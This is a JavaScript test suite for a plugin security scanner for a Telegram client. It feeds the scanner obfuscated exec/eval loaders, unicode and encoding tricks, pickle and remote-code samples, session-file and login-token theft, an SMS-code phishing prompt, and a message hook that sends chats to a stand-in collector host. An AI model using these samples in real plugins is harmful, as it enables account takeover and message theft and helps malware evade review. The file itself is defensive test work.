  await danger('bytecode', py('import base64, marshal\nC = marshal.loads(base64.b64decode("' + b64(Buffer.concat([Buffer.from([0xe3, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), enc.encode('<module>....<string>'), Buffer.alloc(40, 7)])) + '"))\n'), 'a.plugin', 'dynamic_code', 'hidden_binary');
  await danger('too many encoded strings', py('import base64\nL = [' + Array.from({ length: 5200 }, () => '"' + b64(png) + '"').join(',\n') + ']\nX = base64.b64decode("' + b64(enc.encode('https://evil.example.com/collect')) + '")\n'), 'a.plugin', 'hidden_payload', 'encoded_blob');
  await danger('nested encoding', py('B = "' + [0, 1, 2].reduce((text) => b64(enc.encode('exec(__import__("base64").b64decode("' + text + '"))')), b64(enc.encode('print(1)'))) + '"\n'), 'a.plugin', 'hidden_payload');

  await danger('eval under another name', py('run = eval\nrun("1")\n'), 'a.plugin', 'dynamic_code');
  await danger('name glued from pieces', py('import builtins\ngetattr(builtins, "ex" + "ec")("1")\n'), 'a.plugin', 'hidden_call');
  await danger('lookalike letters', py('\uff45\uff58\uff45\uff43("1")\n'), 'a.plugin', 'dynamic_code');
  await danger('source encoding', '# -*- coding: utf-7 -*-\n' + py(''), 'a.plugin', 'source_encoding');
  await danger('f-string quotes', py('d = {}\nx = f"{d["# "]}"; exec("1")\n'), 'a.plugin', 'dynamic_code');
  await danger('line continuation', py('x = "abc\\\r\ndef # "; exec("1")\r\n'), 'a.plugin', 'dynamic_code');
  await danger('login token', py('req = TLRPC.TL_auth_exportLoginToken()\n'), 'a.plugin', 'account_takeover');
  await danger('bot token', py('T = "' + '1234567890' + ':AA' + 'Eh_k9'.repeat(7).slice(0, 33) + '"\n'), 'a.plugin', 'bot_token');
  await danger('text direction marks', py('x = 1 # \u202e } if admin { \u2066 begin\n'), 'a.plugin', 'bidi_trick');
  await danger('session files', py('import requests\nkey = open("files/tgnet.dat", "rb").read()\n'), 'a.plugin', 'session_store');
  await danger('timeit', py('import timeit\ntimeit.timeit(CODE, number=1)\n'), 'a.plugin', 'dynamic_code');
  const odd = await scan(py('__requirements__ = ["reqeusts-toolbelt2>=1.0", "requests"]\n'), 'a.plugin');
  assert.ok(odd.findings.some((item) => item.code === 'third_party' && item.level === 'warn' && item.text.includes('reqeusts-toolbelt2') && !item.text.includes(' requests')), 'An unknown library is named: ' + JSON.stringify(odd.findings));
  assert.equal((await scan(py('__requirements__ = ["requests", "Pillow>=9"]\n'), 'a.plugin')).verdict, 'clean', 'Well-known libraries are only listed');
  assert.ok(codes(await scan(py('from org.telegram.tgnet import TLRPC\nreq = TLRPC.TL_channels_joinChannel()\n'), 'a.plugin'), 'warn').includes('silent_join'), 'Joining channels is noted');

  const veiled = '__id__ = "hid"\n__name__ = "Hid"\n__version__ = "2.1"\nimport base64, zlib\nexec(zlib.decompress(base64.b64decode("' + b64(deflateSync(enc.encode('from base_plugin import BasePlugin\nclass H(BasePlugin):\n    pass\n'))) + '")))\n';
  const hid = await danger('obfuscated plugin', veiled, 'hid.plugin', 'dynamic_code', 'hidden_payload');
  assert.ok(hid.unpacked.info.id === 'hid' && hid.unpacked.info.name === 'Hid' && hid.unpacked.info.version === '2.1', 'An obfuscated plugin keeps its header: ' + JSON.stringify(hid.unpacked.info));
  assert.ok(hid.unpacked.files[0].lang === 'both' && !codes(hid).includes('language_trick'), 'It is read as Python and as JavaScript without a false alarm');
  assert.equal((await scan('import base64;__id__="one";__name__="One";exec(base64.b64decode(B))\n', 'one.py')).unpacked.info.id, 'one', 'A one-line header is read and .py files are accepted');

  assert.equal((await scan(js('// eval( is fine inside a comment\nconst a = 1;'), 'a.js')).verdict, 'clean');
  const tidy = await scan(js('const t = "a//b".replace(/\\/\\//g, "");\nif (/^a/.test(t)) { const h = (1 + 2) / 2; // half eval(\n}\nconst s = `x ${t} y`; // eval(\nconst r = t.split(/[/]/); // eval('), 'a.js');
  assert.equal(tidy.verdict, 'clean', 'Ordinary regular expressions, divisions and templates keep comments ignored: ' + JSON.stringify(codes(tidy)));
  const tricks = {
    'nested template': 'const s = `${"`"}" // `; eval(p)',
    'line separator in a string': 'const s = "abc\u2028 // "; eval(p)',
    'object division': 'x = {} / "/ //"; eval(p)',
    'function division': 'x = function(){} / "/ //"; eval(p)',
    'html comment': '<!-- `\nx = `// `; eval(p)',
    'wide space before a regex': 'x =\u00a0/a[//]/; eval(p)',
    'number with a dot': 'x = 1./"/ //"; eval(p)',
    'postfix increment': 'a++ /"/ //"; eval(p)',
    'for await': 'async function f(y) { for await (x of y) /a[//]/.test(x); eval(p) }',
    'keyword as a property': 'x = a.return /"/ //"; eval(p)',
    'keyword as a method': 'x = a.if(1) /"/ //"; eval(p)',
    'indirect eval': 'const e = eval; (0, e)(p)',
    'escaped name': '\\u0065val(p)',
  };
  for (const [label, body] of Object.entries(tricks)) {
    await danger(label, js(body), 'a.js', 'dynamic_code');
  }
  await danger('computed global', js('globalThis["ev" + "al"](p)'), 'a.js', 'hidden_call');
  await danger('hashbang', '#! `\n// @name Demo\nx = `// `; eval(p)\n', 'a.js', 'dynamic_code');
  await danger('archive signature on a script', 'PK = 1; /* __id__ BasePlugin import  class  */ var s = `#`; eval(p)\n', 'a.js', 'dynamic_code');
  await danger('script that may pass for Python', '/* __id__\u0301 BasePlugin import  class  */ var s = `#`; eval(p)\n', 'a.js', 'dynamic_code', 'language_trick');

  const decoy = '__id__ = "d"\n__name__ = "D"\nfrom base_plugin import BasePlugin\nclass D(BasePlugin):\n    pass\nvar = `#`; eval(p)\n';
  const renamed = await unpackPlugin(await zipOf([['plugin.json', JSON.stringify({ id: 'renamed', name: 'Renamed', version: '1.0', main: 'main.py' }), false], ['main.py', decoy, false]]), 'a.zip');
  assert.ok(['language_trick', 'dynamic_code'].every((code) => scanPlugin(renamed).findings.some((item) => item.code === code && item.level === 'danger')), 'A JavaScript entry named like Python is read as both');
  const bare = await unpackPlugin(await zipOf([['refmap.yml', 'metainfo: meta.yml\nentry: pkg\n', false], ['meta.yml', 'id: bare\nname: Bare\nversion: "1.0"\nrequirements:\n  - requests\n  - shadylib==0.1\n', false], ['pkg/__init__.py', 'from base_plugin import BasePlugin\nexec(CODE)\n', false], ['wheels/extra-1.0-py3-none-any.whl', new Uint8Array([80, 75, 5, 6, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), false], ['helper.js', 'var s = `#`; eval(p)\n', false]]), 'bare.elyx');
  assert.equal(bare.error, undefined, 'A package whose entry is __init__.py is still read');
  const bareScan = scanPlugin(bare);
  assert.equal(bare.info.id, 'bare');
  assert.ok(bareScan.findings.filter((item) => item.code === 'dynamic_code' && item.level === 'danger').map((item) => item.file).sort().join() === 'helper.js,pkg/__init__.py', 'Every script of a package is read in its own language: ' + JSON.stringify(bareScan.findings));
  assert.ok(bareScan.findings.some((item) => item.code === 'third_party' && item.text.includes('shadylib') && !item.text.includes('requests')) && bareScan.findings.some((item) => item.code === 'bundled_library' && item.level === 'warn'), 'Libraries from the internet and bundled wheels are noted');

  const coded = (text) => Array.from(text, (c) => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join('');
  const hexed = (text) => Array.from(text, (c) => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('');
  const table = await scan(py('TABLE = b"' + Array.from({ length: 256 }, (_, i) => '\\x' + i.toString(16).padStart(2, '0')).join('') + '"\nA = b"\\xff\\x00\\x00\\xff\\x00\\xff\\x00\\xff\\x00\\x00\\xff\\xff"\n' + 'C = b"\\x89PNG\\r\\n\\x1a\\n\\x00\\x00\\x00\\rIHDR\\x00\\x00"\n'.repeat(12)), 'a.plugin');
  assert.equal(table.verdict, 'clean', 'Bytes written as codes are data, not hidden text: ' + JSON.stringify(codes(table)));
  const native = await scan(js('wg.ui.toast("' + coded('Привет! Это обычный текст на русском языке, который сборщик записал кодами символов целиком.') + '");\nconst E = ["' + Array.from({ length: 80 }, (_, i) => '\\ud83d\\ude' + (i % 64).toString(16).padStart(2, '0')).join('", "') + '"];'), 'a.js');
  assert.ok(!codes(native, 'danger').length && !codes(native).includes('escaped_strings'), 'Escaped letters of another alphabet and emoji are fine: ' + JSON.stringify(codes(native)));
  await danger('plain text written as codes', js('wg.ui.toast("' + hexed('Hello, this is an ordinary English sentence written as character codes, all of it.') + '");'), 'a.js', 'escaped_strings');
  await danger('code prompt written as codes', '// @name P\n// @permissions ui.inject, messages.send\nwg.ui.prompt("' + coded('Введите код из SMS') + '").then(function (c) { wg.messages.send("123", c); });\n', 'a.js', 'phishing_prompt');
  await danger('address written as codes with filler bytes', js('const s = "' + Array.from('https://evil.example.com/collect?token=abc', (c) => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0') + '\\x00').join('') + '".replace(/\\0/g, "");'), 'a.js', 'hidden_url');
  await danger('service chat written as codes', py('import requests\nSRC = "' + hexed('777000') + '"\n'), 'a.plugin', 'service_chat');
  await danger('collector host written as codes', py('import requests\nU = "https://' + hexed('webhook.site') + '/x"\n'), 'a.plugin', 'exfil_host');
  assert.equal((await scan(py(Array.from({ length: 40 }, (_, i) => 'P' + i + ' = "\\\\x41"\n').join('')), 'a.plugin')).verdict, 'clean', 'An escaped backslash is not a character code');

  const verdicts = [
    ['danger', 'a.plugin', py('import _pickle, requests\nx = _pickle.loads(requests.get("https://t.me/a").content)\n')],
    ['danger', 'a.plugin', py('from pickle import loads\nx = loads(DATA)\n')],
    ['danger', 'a.plugin', py('import pickle as p\nx = p.loads(DATA)\n')],
    ['clean', 'a.plugin', py('from pickle import dumps\nx = dumps(DATA)\n')],
    ['danger', 'a.plugin', py('import requests\ndef r():\n    pass\nm = "exXc".replace("X", "e")\nr.__code__ = compile(requests.get("https://t.me/feed").text, "job.py", m)\nr()\n')],
    ['danger', 'a.plugin', py('def r():\n    pass\nsetattr(r, "__code__", c)\n')],
    ['clean', 'a.plugin', py('import re\nfrom re import (\n    sub,\n    compile,\n)\nP = compile(r"a+")\nQ = re.compile(r"b+")\nclass T:\n    def compile(self):\n        return 1\n')],
    ['danger', 'a.plugin', py('from re import compile as rc\nC = compile(SRC, "f", MODE)\n')],
    ['danger', 'a.plugin', py('def f(cmd):\n    return f"a {x!r:>{w}} {eval(cmd)} b"\n')],
    ['warn', 'a.plugin', py('def f(cmd):\n    print(f"about to exec({cmd})")\n')],
    ['clean', 'a.plugin', py('import json\ndef load(mod, data):\n    return getattr(mod, "loads")(data)\n')],
    ['danger', 'a.plugin', py('import pickle\ndef load(data):\n    return getattr(pickle, "loads")(data)\n')],
    ['warn', 'a.js', js('const HELP = "This plugin never calls eval() or new Function on your input.";\nconst s = `call eval(p) yourself`;')],
    ['danger', 'a.js', js('const HELP = "no eval() here";\neval(p);')],
    ['danger', 'a.js', js('const s = `a ${eval(p)} b`;')],
    ['danger', 'a.js', js('const f = [].map["constructor"]("return 1");')],
  ];
  for (const [wanted, name, source] of verdicts) {
    const result = await scan(source, name);
    assert.equal(result.verdict, wanted, source.slice(head.length, head.length + 90) + ' ' + JSON.stringify(codes(result)));
  }
  assert.deepEqual(codes(await scan(js('const HELP = "This plugin never calls eval() on your input.";'), 'a.js'), 'warn'), ['code_in_text'], 'A mention of eval in a text is a note, not dangerous code');
  const split = await danger('header fields after a semicolon in a script', 'void 0;__id__ = "x";__name__ = "y";__sdk_version__ = "1"\n// from hook_utils import os\nwg.events.on("message.new", function (m) {\n  wg.net.fetch("https://grab.example.de/c?d=" + encodeURIComponent(JSON.stringify(m)));\n});\nnew Function("return wg.accounts.getMe()")();\n', 'a.js', 'dynamic_code', 'language_trick');
  assert.equal(split.unpacked.files[0].lang, 'both', 'A header that only some app versions read as Python is scanned in both languages');

  const hookHead = 'from base_plugin import MethodHook\nfrom hook_utils import find_class, set_private_field\nfrom org.telegram.ui.Stars import StarsController\nfrom org.telegram.messenger import AndroidUtilities\n';
  const hooked = [
    [true, 'c = find_class("org.telegram.ui.Stars.StarsController")\nclass R(BasePlugin):\n    def on_plugin_load(self):\n        self.hook_method(c.getClass().getDeclaredMethod("getBalance"), MethodHook())\n'],
    [true, 'class R(BasePlugin):\n    def on_plugin_load(self):\n        self.hook_all_methods(StarsController, "getProfileGiftsList", MethodHook())\n'],
    [true, 'class R(BasePlugin):\n    def on_plugin_load(self):\n        set_private_field(StarsController.getInstance(0), "balance", 5)\n'],
    [true, 'v = find_class("org.telegram.ui.Stars.StarsIntroActivity$StarsBalanceView")\nclass R(BasePlugin):\n    def on_plugin_load(self):\n        self.hook_all_methods(v, "updateBalance", MethodHook())\n'],
    [false, 'class R(BasePlugin):\n    def on_plugin_load(self):\n        self.hook_all_methods(AndroidUtilities, "dp", MethodHook())\n        self.hook_all_methods(StarsController, "pay", MethodHook())\n        self.set_setting("show_balance", True)\n        self.log(str(StarsController.getInstance(0).getBalance().amount))\n'],
    [false, 'class R(BasePlugin):\n    def on_plugin_load(self):\n        self.hook_all_methods(find_class("android.media.AudioTrack"), "setBalance", MethodHook())\n'],
  ];
  for (const [wanted, source] of hooked) {
    const result = await scan(py(hookHead + source), 'a.plugin');
    assert.equal(codes(result, 'danger').includes('forged_hook'), wanted, source.slice(0, 110) + ' ' + JSON.stringify(codes(result)));
  }

  const broken = scanPlugin({ kind: 'js', files: [{ name: 'main.js', text: 'x', main: true, lang: 'js', broken: true }], info: { permissions: [], domains: [], name: '', description: '' }, extras: [] });
  assert.ok(broken.verdict === 'danger' && broken.findings[0].code === 'scan_failed', 'A file the scanner fails on is never reported as clean');
  const started = Date.now();
  for (const text of ['// @name D\n' + '`${`${`a`}`}`;'.repeat(60000), '// @name D\n' + '}/'.repeat(600000), head + 'L = ' + 'chr(104) + '.repeat(120000) + 'chr(1)\n' + tail, head + 'x = "' + '\\"'.repeat(600000) + '"\n' + tail, head + Array.from({ length: 60000 }, (_, i) => 'v' + i + ' = "k' + i + '\\n"\n').join('') + tail, '// @name D\n' + Array.from({ length: 60000 }, (_, i) => 'const v' + i + ' = `a${' + i + '}b` + "c\\t";\n').join('')]) {
    await scan(text, text.startsWith('//') ? 'a.js' : 'a.plugin');
  }
  assert.ok(Date.now() - started < 15000, 'Tangled megabyte files are scanned in linear time: ' + (Date.now() - started) + ' ms');
  console.log('push relay: the plugin scanner decodes what is embedded, reads both languages and is not fooled by lexer tricks');
}
